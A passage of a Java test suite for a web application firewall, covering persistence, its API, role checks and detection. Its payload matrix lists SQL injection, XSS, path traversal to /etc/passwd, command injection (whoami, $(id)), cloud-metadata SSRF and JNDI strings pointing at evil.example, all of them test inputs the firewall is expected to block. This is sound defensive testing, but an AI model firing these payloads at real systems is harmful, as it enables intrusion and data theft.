        ThreatGateFacade firstSession = openFacade(reloadDir, baseConfigPath, examplePath, RELOAD_TEST_DB, true);
        User reloadAdmin = firstSession.getAuthService().login(
                AuthService.DEFAULT_ADMIN_EMAIL,
                AuthService.DEFAULT_ADMIN_PASSWORD
        );
        firstSession.getAuthService().register("persisted@threatgate.dev", "Persist123!", 1);
        firstSession.getRuleService().addRule(reloadAdmin, "other", "\\breload_marker\\b", 77, "Reload marker rule");
        firstSession.getTrafficPipelineService().processSingleRequest(
                new InspectionRequest(1, "203.0.113.55", "POST", "/comments", "comment=<script>alert(9)</script>", "reload-test"));
        firstSession.getBruteForceService().manualBlockIp(reloadAdmin, "198.51.100.250", "Persisted block", null);
        firstSession.shutdown();

        ThreatGateFacade secondSession = openFacade(reloadDir, baseConfigPath, examplePath, RELOAD_TEST_DB, false);
        User persistedUser = secondSession.getAuthService().login("persisted@threatgate.dev", "Persist123!");
        List<DetectionRule> reloadedRules = secondSession.getRuleDao().findAllByOrg(1);
        List<AttackLog> reloadedLogs = secondSession.getAttackLogService().listAllLogs(1);
        List<BlockedIp> reloadedBlocks = secondSession.getBruteForceService().listBlockedIps(reloadAdmin);
        boolean ruleCachedAfterRestart = secondSession.getRuleService().listRules(1).stream()
                .anyMatch(rule -> rule.getPattern().contains("reload_marker"));
        secondSession.shutdown();

        assertCondition("persisted@threatgate.dev".equals(persistedUser.getEmail())
                        && reloadedRules.size() == RuleService.DEFAULT_RULE_COUNT + 1
                        && reloadedLogs.size() == 1
                        && "203.0.113.55".equals(reloadedLogs.get(0).getIpAddress())
                        && "comment=<script>alert(9)</script>".equals(reloadedLogs.get(0).getRequestBody())
                        && reloadedBlocks.stream().anyMatch(b -> "198.51.100.250".equals(b.getIpAddress())),
                "Test 9.5: MySQL persisted users, rules, attack_logs (with request_body), and blocked_ips across restart");
        assertCondition(ruleCachedAfterRestart,
                "Test 9.6: Custom rule reloaded from MySQL into the in-memory rule cache after restart");

        DatabaseConfig downConfig = buildTestConfig(baseConfigPath, examplePath, DOWN_TEST_DB);
        downConfig.setUrl("jdbc:mysql://127.0.0.1:1/" + DOWN_TEST_DB + "?useSSL=false&connectTimeout=1500");
        downConfig.setServerUrl("jdbc:mysql://127.0.0.1:1/?useSSL=false&connectTimeout=1500");
        String downCfgPath = testDataDir + File.separator + "down.properties";
        downConfig.saveToFile(downCfgPath);
        ThreatGateFacade downSession = new ThreatGateFacade(testDataDir, downCfgPath, examplePath, 0L);
        TrafficPipelineService.WafDecision downDecision = downSession.getTrafficPipelineService().processSingleRequest(
                new InspectionRequest(1, "203.0.113.88", "GET", "/home", "", "db-down"));
        downSession.shutdown();
        assertCondition(!downSession.isDatabaseActive() && downDecision.isBlocked() && downDecision.getHttpStatus() == 503,
                "Test 9.7: MySQL unreachable -> facade reports inactive and WAF fails closed with HTTP 503");
    }

    private static void runTryMode500Test(String testDataDir, String baseConfigPath, String examplePath)
            throws Exception {
        String tryDir = testDataDir + File.separator + "try_mode_500";
        ThreatGateFacade tryFacade = openFacade(tryDir, baseConfigPath, examplePath, TRY_TEST_DB, true);
        try {
            User admin = tryFacade.getAuthService().login(
                    AuthService.DEFAULT_ADMIN_EMAIL,
                    AuthService.DEFAULT_ADMIN_PASSWORD
            );
            TrafficPipelineService.TryModeReport report =
                    tryFacade.runTryModeDemo(admin.getOrgId(), TrafficPipelineService.DEFAULT_TRY_MODE_REQUESTS);

            assertCondition(report.getSubmittedCount() == 500 && report.getProcessedCount() == 500,
                    "Test 10.1: Try Mode generated and processed all 500 presentation requests");
            assertCondition(report.getAllowedCount() > 0 && report.getBlockedCount() > 0,
                    "Test 10.2: Try Mode produced realistic allowed (" + report.getAllowedCount()
                            + ") and blocked (" + report.getBlockedCount() + ") traffic");

            Map<String, Long> cats = report.getCategoryBreakdown();
            assertCondition(cats.containsKey("none")
                            && cats.containsKey("sqli")
                            && cats.containsKey("xss")
                            && cats.containsKey("path_traversal")
                            && cats.containsKey("brute_force"),
                    "Test 10.3: Try Mode populated all 5 WAF categories (none, sqli, xss, path_traversal, brute_force)");

            Map<String, Long> counts = tryFacade.getSchemaInitializer().countAllTables();
            List<BlockedIp> blocks = tryFacade.getBruteForceService().listBlockedIps(admin);
            assertCondition(counts.get("attack_logs") >= 500L && blocks.size() >= 2,
                    "Test 10.4: Try Mode persisted >=500 attack_logs and >=2 auto-blocked IPs into MySQL");

            List<TrafficPipelineService.WafDecision> samples = report.getSampleDecisions();
            boolean allSamplesReplayable = !samples.isEmpty() && samples.size() <= 15
                    && samples.stream().allMatch(d -> tryFacade.getTrafficPipelineService().isStatelessDecisionReproducible(d.getLog()));
            assertCondition(allSamplesReplayable,
                    "Test 10.5: All Try Mode display samples reproduce exact BLOCKED/ALLOWED verdict from a fresh IP");
        } finally {
            tryFacade.shutdown();
        }
    }

    private static void runWebApiBridgeTests(ThreatGateFacade facade) throws Exception {
        WebApiServer server = new WebApiServer(facade, 0);
        server.start();
        String baseUrl = "http://127.0.0.1:" + server.getPort();
        String adminToken;
        String viewerToken;
        try {
            String loginBody = JsonCodec.stringify(Map.of(
                    "email", AuthService.DEFAULT_ADMIN_EMAIL,
                    "password", AuthService.DEFAULT_ADMIN_PASSWORD
            ));
            HttpResponse loginRes = sendHttp(baseUrl + "/api/auth/login", "POST", loginBody, null);
            Map<String, Object> loginJson = JsonCodec.parseObject(loginRes.body);
            adminToken = String.valueOf(loginJson.get("token"));
            assertCondition(loginRes.status == 200 && adminToken != null && !adminToken.isEmpty(),
                    "Test 11.1: WebApiServer POST /api/auth/login issued Bearer token");

            HttpResponse statsRes = sendHttp(baseUrl + "/api/dashboard/stats", "GET", null, adminToken);
            Map<String, Object> statsJson = JsonCodec.parseObject(statsRes.body);
            assertCondition(statsRes.status == 200 && statsJson.containsKey("totalRequests"),
                    "Test 11.2: WebApiServer GET /api/dashboard/stats returned live stats JSON");

            HttpResponse tablesRes = sendHttp(baseUrl + "/api/dashboard/tables", "GET", null, adminToken);
            Map<String, Object> tablesJson = JsonCodec.parseObject(tablesRes.body);
            boolean hasAllTables = tablesRes.status == 200
                    && tablesJson.get("tableCount") instanceof Number tc && tc.intValue() >= 5
                    && tablesJson.get("tables") instanceof List<?> tblList && tblList.size() >= 5;
            assertCondition(hasAllTables,
                    "Test 11.2b: WebApiServer GET /api/dashboard/tables returned live MySQL table names & row counts");

            String inspectBody = JsonCodec.stringify(Map.of(
                    "ip_address", "198.51.100.77",
                    "method", "POST",
                    "path", "/api/users?id=1' '1'='1"
            ));
            HttpResponse inspectRes = sendHttp(baseUrl + "/api/waf/inspect", "POST", inspectBody, adminToken);
            Map<String, Object> inspectJson = JsonCodec.parseObject(inspectRes.body);
            assertCondition(inspectRes.status == 200 && Boolean.TRUE.equals(inspectJson.get("blocked")),
                    "Test 11.3: WebApiServer POST /api/waf/inspect blocked SQLi payload");

            String postBodyInspect = JsonCodec.stringify(Map.of(
                    "ip_address", "192.0.2.55",
                    "method", "POST",
                    "path", "/comments",
                    "body", "<script>document.cookie</script>"
            ));
            HttpResponse postBodyRes = sendHttp(baseUrl + "/api/waf/inspect", "POST", postBodyInspect, adminToken);
            Map<String, Object> postBodyJson = JsonCodec.parseObject(postBodyRes.body);
            boolean bodyPersisted = postBodyRes.status == 200
                    && Boolean.TRUE.equals(postBodyJson.get("blocked"))
                    && postBodyJson.get("log") instanceof Map<?, ?> logMap
                    && "<script>document.cookie</script>".equals(logMap.get("request_body"));
            assertCondition(bodyPersisted,
                    "Test 11.3b: WebApiServer persisted and returned request_body in attack log");

            String viewerLoginBody = JsonCodec.stringify(Map.of(
                    "email", AuthService.DEFAULT_VIEWER_EMAIL,
                    "password", AuthService.DEFAULT_VIEWER_PASSWORD
            ));
            viewerToken = String.valueOf(JsonCodec.parseObject(
                    sendHttp(baseUrl + "/api/auth/login", "POST", viewerLoginBody, null).body).get("token"));
            HttpResponse viewerBlockedRes = sendHttp(baseUrl + "/api/dashboard/blocked-ips", "GET", null, viewerToken);
            assertCondition(viewerBlockedRes.status == 403,
                    "Test 11.4: WebApiServer enforced HTTP 403 RBAC on viewer accessing blocked-ips");
        } finally {
            server.stop();
        }

        WebApiServer restartedServer = new WebApiServer(facade, 0);
        restartedServer.start();
        String restartedUrl = "http://127.0.0.1:" + restartedServer.getPort();
        try {
            HttpResponse rulesRes = sendHttp(restartedUrl + "/api/dashboard/rules", "GET", null, adminToken);
            Map<String, Object> rulesJson = JsonCodec.parseObject(rulesRes.body);
            boolean hasDefaultRules = rulesJson.get("rules") instanceof List<?> rulesList
                    && rulesList.size() >= RuleService.DEFAULT_RULE_COUNT;
            assertCondition(rulesRes.status == 200 && hasDefaultRules,
                    "Test 11.5: WebApiServer verified stateless signed Bearer token after restart");

            HttpResponse tamperedRes = sendHttp(restartedUrl + "/api/dashboard/rules", "GET", null, adminToken + "x");
            assertCondition(tamperedRes.status == 401,
                    "Test 11.6: WebApiServer rejected tampered Bearer token with HTTP 401");

            String viewerInspectBody = JsonCodec.stringify(Map.of(
                    "ip_address", "203.0.113.15",
                    "method", "GET",
                    "path", "/search?q=benign"
            ));
            HttpResponse viewerInspectRes = sendHttp(restartedUrl + "/api/waf/inspect", "POST", viewerInspectBody, viewerToken);
            Map<String, Object> viewerInspectJson = JsonCodec.parseObject(viewerInspectRes.body);
            assertCondition(viewerInspectRes.status == 200 && Boolean.FALSE.equals(viewerInspectJson.get("blocked")),
                    "Test 11.7: Viewer inspected benign request via stateless token with HTTP 200 ALLOWED");

            HttpResponse healthRes = sendHttp(restartedUrl + "/api/health", "GET", null, null);
            Map<String, Object> healthJson = JsonCodec.parseObject(healthRes.body);
            assertCondition(healthRes.status == 200
                            && Boolean.TRUE.equals(healthJson.get("ok"))
                            && Boolean.TRUE.equals(healthJson.get("databaseActive")),
                    "Test 11.8: WebApiServer GET /api/health reported ok=true and databaseActive=true");

            HttpResponse unauthRes = sendHttp(restartedUrl + "/api/dashboard/rules", "GET", null, null);
            assertCondition(unauthRes.status == 401,
                    "Test 11.9: WebApiServer rejected unauthenticated request with HTTP 401");
        } finally {
            restartedServer.stop();
        }

        List<Object> tags = new ArrayList<>();
        tags.add("sqli");
        tags.add(75L);
        Map<String, Object> nested = new LinkedHashMap<>();
        nested.put("active", Boolean.TRUE);
        nested.put("note", "line1\n\"quoted\"");
        nested.put("empty", null);
        nested.put("tags", tags);
        Map<String, Object> parsedCodec = JsonCodec.parseObject(JsonCodec.stringify(nested));
        boolean codecOk = Boolean.TRUE.equals(parsedCodec.get("active"))
                && "line1\n\"quoted\"".equals(parsedCodec.get("note"))
                && parsedCodec.containsKey("empty")
                && parsedCodec.get("empty") == null
                && parsedCodec.get("tags") instanceof List<?> parsedTags
                && parsedTags.size() == 2
                && "sqli".equals(parsedTags.get(0));
        assertCondition(codecOk,
                "Test 11.10: JsonCodec round-tripped nested map, list, null, boolean, and escaped strings");
    }

    private interface Action {
        void run() throws Exception;
    }

    private static void expectThrows(Class<? extends Exception> expected, Action action, String message) {
        try {
            action.run();
        } catch (Exception e) {
            assertCondition(expected.isInstance(e), message + " (got " + e.getClass().getSimpleName() + ")");
            return;
        }
        fail(message + " (no exception thrown)");
    }

    private static void runPayloadMatrixTests(ThreatGateFacade facade) {
        DetectionEngine engine = facade.getDetectionEngine();
        List<DetectionRule> rules = facade.getRuleService().getActiveRules(1);
        Map<Integer, Pattern> compiled = facade.getRuleService().getCompiledPatternsSnapshot();

        String[][] malicious = {
            {"GET", "/api/users?id=1' OR '1'='1", "", "sqli-01 quote tautology"},
            {"GET", "/api/users?id=1 OR 1=1", "", "sqli-02 numeric tautology"},
            {"GET", "/api/users?id=1' '1'='1", "", "sqli-03 bare quoted tautology"},
            {"GET", "/api/ 1=1", "", "sqli-04 bare 1=1 in path"},
            {"GET", "/products?id=1 UNION SELECT username,password FROM users", "", "sqli-05 union select"},
            {"GET", "/login?user=admin'--", "", "sqli-06 quote comment"},
            {"GET", "/items?id=1; DROP TABLE users", "", "sqli-07 stacked query"},
            {"GET", "/items?id=1 AND SLEEP(5)", "", "sqli-08 time based"},
            {"GET", "/items?id=1%20UNION%20SELECT%201,2,3", "", "sqli-09 url encoded union"},
            {"GET", "/items?id=1/*!50000UNION*//*!50000SELECT*/1,2", "", "sqli-10 mysql versioned comment"},
            {"GET", "/items?q=%2527%2520OR%25201%253D1", "", "sqli-11 double encoded"},
            {"POST", "/search", "q=' OR 'a'='a", "sqli-12 body tautology"},
            {"GET", "/x?id=1 AND (SELECT 1 FROM information_schema.tables)", "", "sqli-13 information_schema"},
            {"GET", "/search?q=<script>alert(1)</script>", "", "xss-01 script tag"},
            {"GET", "/search?q=<img src=x onerror=alert(1)>", "", "xss-02 onerror"},
            {"GET", "/go?u=javascript:alert(1)", "", "xss-03 javascript scheme"},
            {"GET", "/go?u=jav%09ascript:alert(1)", "", "xss-04 tab obfuscated scheme"},
            {"GET", "/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "", "xss-05 encoded script"},
            {"POST", "/comments", "<svg onload=alert(1)>", "xss-06 svg onload body"},
            {"GET", "/s?q=<iframe src=//evil.example>", "", "xss-07 iframe"},
            {"GET", "/s?q=<body onload=alert(1)>", "", "xss-08 body onload"},
            {"GET", "/s?q=document.cookie", "", "xss-09 document.cookie"},
            {"GET", "/files?name=../../etc/passwd", "", "lfi-01 plain traversal"},
            {"GET", "/files?name=..%2f..%2f..%2fetc%2fpasswd", "", "lfi-02 encoded traversal"},
            {"GET", "/files?name=%252e%252e%252f%252e%252e%252fetc/passwd", "", "lfi-03 double encoded"},
            {"GET", "/files?name=..\\..\\windows\\win.ini", "", "lfi-04 windows traversal"},
            {"GET", "/download?file=....//....//etc/passwd", "", "lfi-05 nested dots"},
            {"GET", "/static/..;/..;/admin", "", "lfi-06 matrix traversal"},
            {"GET", "/view?page=file:///etc/passwd", "", "lfi-07 file wrapper"},
            {"GET", "/a?f=/.env", "", "lfi-08 dotfile"},
            {"GET", "/a?f=x%00.jpg", "", "lfi-09 null byte"},
            {"GET", "/ping?host=127.0.0.1;cat /etc/passwd", "", "rce-01 semicolon cat"},
            {"GET", "/ping?host=8.8.8.8|whoami", "", "rce-02 pipe whoami"},
            {"GET", "/fetch?url=http://169.254.169.254/latest/meta-data/", "", "ssrf-01 cloud metadata"},
            {"GET", "/t?n=${jndi:ldap://evil.example/a}", "", "ssti-01 jndi"},
            {"GET", "/h?x=%0d%0aSet-Cookie:a=b", "", "crlf-01 header injection"},
            {"POST", "/x", "cmd=$(id)", "rce-03 command substitution body"},
        };
        for (String[] row : malicious) {
            InspectionResult result = engine.inspect(
                    new InspectionRequest(1, "10.9.9.9", row[0], row[1], row[2], "Mozilla/5.0"), rules, compiled);
            assertCondition(result.isBlocked(), "Matrix BLOCK  [" + row[3] + "]");
        }

        InspectionResult scanner = engine.inspect(
                new InspectionRequest(1, "10.9.9.9", "GET", "/", "", "sqlmap/1.7.2#stable"), rules, compiled);
        assertCondition(scanner.isBlocked(), "Matrix BLOCK  [scanner-01 sqlmap user agent]");

        String[][] benign = {
            {"GET", "/search?q=hello world", "", "ok-01 plain search"},
            {"GET", "/api/products?id=1", "", "ok-02 numeric id"},
            {"POST", "/login", "email=a@b.com&password=Secret123", "ok-03 normal login body"},
            {"GET", "/about", "", "ok-04 static page"},
            {"GET", "/blog/2024/10/my-first-post", "", "ok-05 blog path"},
            {"GET", "/search?q=O'Brien", "", "ok-06 apostrophe name"},
            {"GET", "/search?q=please select your plan from the menu", "", "ok-07 weak select/from words"},
            {"GET", "/api/users?name=John&age=30", "", "ok-08 two params"},
            {"GET", "/images/logo.png", "", "ok-09 image"},
            {"GET", "/css/site.css?v=3", "", "ok-10 css version"},
            {"POST", "/comments", "Great article, thanks!", "ok-11 comment body"},
            {"GET", "/search?q=2024-12-13", "", "ok-12 date"},
            {"GET", "/api/v1/orders?status=shipped&page=2", "", "ok-13 filters"},
            {"GET", "/products?category=books&sort=price_desc", "", "ok-14 sort"},
            {"POST", "/contact", "name=Ann&msg=Hello, I need help with my order", "ok-15 contact form"},
            {"GET", "/docs/getting-started", "", "ok-16 docs"},
            {"GET", "/feed.xml", "", "ok-17 feed"},
            {"GET", "/search?q=cat+food", "", "ok-18 plus sign"},
            {"GET", "/user/profile?id=42", "", "ok-19 profile"},
            {"GET", "/api/health", "", "ok-20 health"},
            {"GET", "/robots.txt", "", "ok-21 robots"},
            {"GET", "/search?q=javascript tutorial", "", "ok-22 word javascript"},
            {"GET", "/search?q=drop shipping", "", "ok-23 word drop"},
            {"GET", "/search?q=script tutorial", "", "ok-24 word script"},
            {"GET", "/files?name=report.pdf", "", "ok-25 file name"},
        };
        for (String[] row : benign) {
            InspectionResult result = engine.inspect(
                    new InspectionRequest(1, "10.8.8.8", row[0], row[1], row[2], "Mozilla/5.0"), rules, compiled);
            assertCondition(!result.isBlocked(), "Matrix ALLOW  [" + row[3] + "]");
        }
    }

    private static void runInputValidationTests(ThreatGateFacade facade, User admin, User viewer) throws Exception {
        AuthService auth = facade.getAuthService();
        RuleService rules = facade.getRuleService();

        expectThrows(AuthenticationException.class, () -> auth.login("", "x"), "Test 13.1: Blank email rejected");
        expectThrows(AuthenticationException.class, () -> auth.login("a@b.com", null), "Test 13.2: Null password rejected");
        expectThrows(AuthenticationException.class,
                () -> auth.login("admin@threatgate.dev' OR '1'='1", "x"),
                "Test 13.3: SQL injection in login email neutralised by PreparedStatement");
        expectThrows(InvalidDataException.class, () -> auth.register("not-an-email", "Password123", 1),
                "Test 13.4: Invalid email rejected on register");
        expectThrows(InvalidDataException.class, () -> auth.register("short@threatgate.dev", "short", 1),
                "Test 13.5: Short password rejected on register");
        expectThrows(InvalidDataException.class, () -> auth.register("org@threatgate.dev", "Password123", 0),
                "Test 13.6: Non-positive organization id rejected");
        expectThrows(InvalidDataException.class, () -> rules.addRule(admin, "sqli", "abc", 0, "w0"),
                "Test 13.7: Rule weight 0 rejected");
        expectThrows(InvalidDataException.class, () -> rules.addRule(admin, "sqli", "abc", 101, "w101"),
                "Test 13.8: Rule weight 101 rejected");
        expectThrows(InvalidDataException.class, () -> rules.addRule(admin, "sqli", "([unclosed", 50, "bad regex"),
                "Test 13.9: Invalid regex rejected");
        expectThrows(InvalidDataException.class, () -> rules.addRule(admin, "bogus", "abc", 50, "bad category"),
                "Test 13.10: Unknown category rejected");
        expectThrows(InvalidDataException.class, () -> rules.addRule(admin, "sqli", "  ", 50, "blank pattern"),
                "Test 13.11: Blank pattern rejected");
        expectThrows(UnauthorizedRoleException.class, () -> rules.addRule(viewer, "sqli", "abc", 50, "viewer"),
                "Test 13.12: Viewer cannot add rules");
        expectThrows(UnauthorizedRoleException.class,
                () -> facade.getBruteForceService().manualBlockIp(viewer, "1.2.3.4", "x", null),
                "Test 13.13: Viewer cannot block IPs");
        expectThrows(InvalidDataException.class,
                () -> facade.getBruteForceService().manualBlockIp(admin, "  ", "x", null),
                "Test 13.14: Blank IP rejected on manual block");
        expectThrows(EntityNotFoundException.class,
                () -> facade.getBruteForceService().unblockIp(admin, 999999),
                "Test 13.15: Unblocking an unknown record id raises EntityNotFoundException");
        expectThrows(EntityNotFoundException.class, () -> rules.updateRule(admin, 999999, true, null),
                "Test 13.16: Updating an unknown rule raises EntityNotFoundException");
        expectThrows(EntityNotFoundException.class, () -> rules.deleteRule(admin, 999999),
                "Test 13.17: Deleting an unknown rule raises EntityNotFoundException");
        expectThrows(UnauthorizedRoleException.class, () -> facade.getAuthService().listUsers(viewer),
                "Test 13.18: Viewer cannot extract the users table");
        expectThrows(UnauthorizedRoleException.class, () -> auth.requireRole(null, "admin"),
                "Test 13.19: Null actor rejected by role check");

        List<AttackLog> clampedPage = facade.getAttackLogService().getPagedLogs(1, -5, 1000, "all", "all");
        assertCondition(clampedPage.size() <= 100, "Test 13.20: Page size clamped to 100 and negative page to 1");
        List<AttackLog> clampedRecent = facade.getAttackLogService().listRecentLogs(1, 0);
        assertCondition(clampedRecent.size() <= 1, "Test 13.21: Recent-log limit clamped to at least 1");

        DetectionEngine engine = facade.getDetectionEngine();
        List<DetectionRule> active = rules.getActiveRules(1);
        Map<Integer, Pattern> compiled = rules.getCompiledPatternsSnapshot();
        InspectionResult emptyUrl = engine.inspect(new InspectionRequest(1, "1.1.1.1", "GET", "", "", ""), active, compiled);
        assertCondition(!emptyUrl.isBlocked(), "Test 13.22: Empty URL handled without error");
        InspectionResult nullParts = engine.inspect(new InspectionRequest(1, "1.1.1.1", "GET", "/x", null, null), active, compiled);
        assertCondition(!nullParts.isBlocked(), "Test 13.23: Null body and user-agent handled without error");
        String padding = "a".repeat(30_000);
        InspectionResult tailAttack = engine.inspect(
                new InspectionRequest(1, "1.1.1.1", "POST", "/upload", padding + "<script>alert(1)</script>", "Mozilla/5.0"),
                active, compiled);
        assertCondition(tailAttack.isBlocked(), "Test 13.24: Attack hidden after 30 KB of padding still detected");
    }

    private static HttpResponse sendHttp(String url, String method, String body, String token) throws Exception {
        HttpURLConnection conn = (HttpURLConnection) URI.create(url).toURL().openConnection();
        conn.setRequestMethod(method);
        conn.setRequestProperty("Content-Type", "application/json");
        if (token != null) {
            conn.setRequestProperty("Authorization", "Bearer " + token);
        }
        if (body != null) {
            conn.setDoOutput(true);
            try (OutputStream out = conn.getOutputStream()) {
                out.write(body.getBytes(StandardCharsets.UTF_8));
            }
        }
        int status = conn.getResponseCode();
        InputStream stream = status >= 400 ? conn.getErrorStream() : conn.getInputStream();
        String respBody = "";
        if (stream != null) {
            try (InputStream in = stream; ByteArrayOutputStream buf = new ByteArrayOutputStream()) {
                byte[] chunk = new byte[2048];
                int n;
                while ((n = in.read(chunk)) != -1) {
                    buf.write(chunk, 0, n);
                }
                respBody = buf.toString(StandardCharsets.UTF_8);
            }
        }
        return new HttpResponse(status, respBody);
    }

    private static final class HttpResponse {
        private final int status;
        private final String body;

        private HttpResponse(int status, String body) {
            this.status = status;
            this.body = body;
        }
    }

    private static String resolveBackendBaseDir() {
        File nestedExample = new File("backend" + File.separator + "db.properties.example");
        File nestedSrc = new File("backend" + File.separator + "src");
        if (nestedExample.exists() || nestedSrc.exists()) {
            return "backend";
        }
        return ".";
    }

    private static void deleteRecursive(File target) {
        if (!target.exists()) {
            return;
        }
        if (target.isDirectory()) {
            File[] children = target.listFiles();
            if (children != null) {
                for (File child : children) {
                    deleteRecursive(child);
                }
            }
        }
        target.delete();
    }

    private static void assertCondition(boolean condition, String message) {
        if (condition) {
            passCount++;
            System.out.println("  [PASS] " + message);
        } else {
            fail(message);
        }
    }

    private static void fail(String message) {
        System.err.println("  [FAIL] " + message);
        System.exit(1);
    }
}
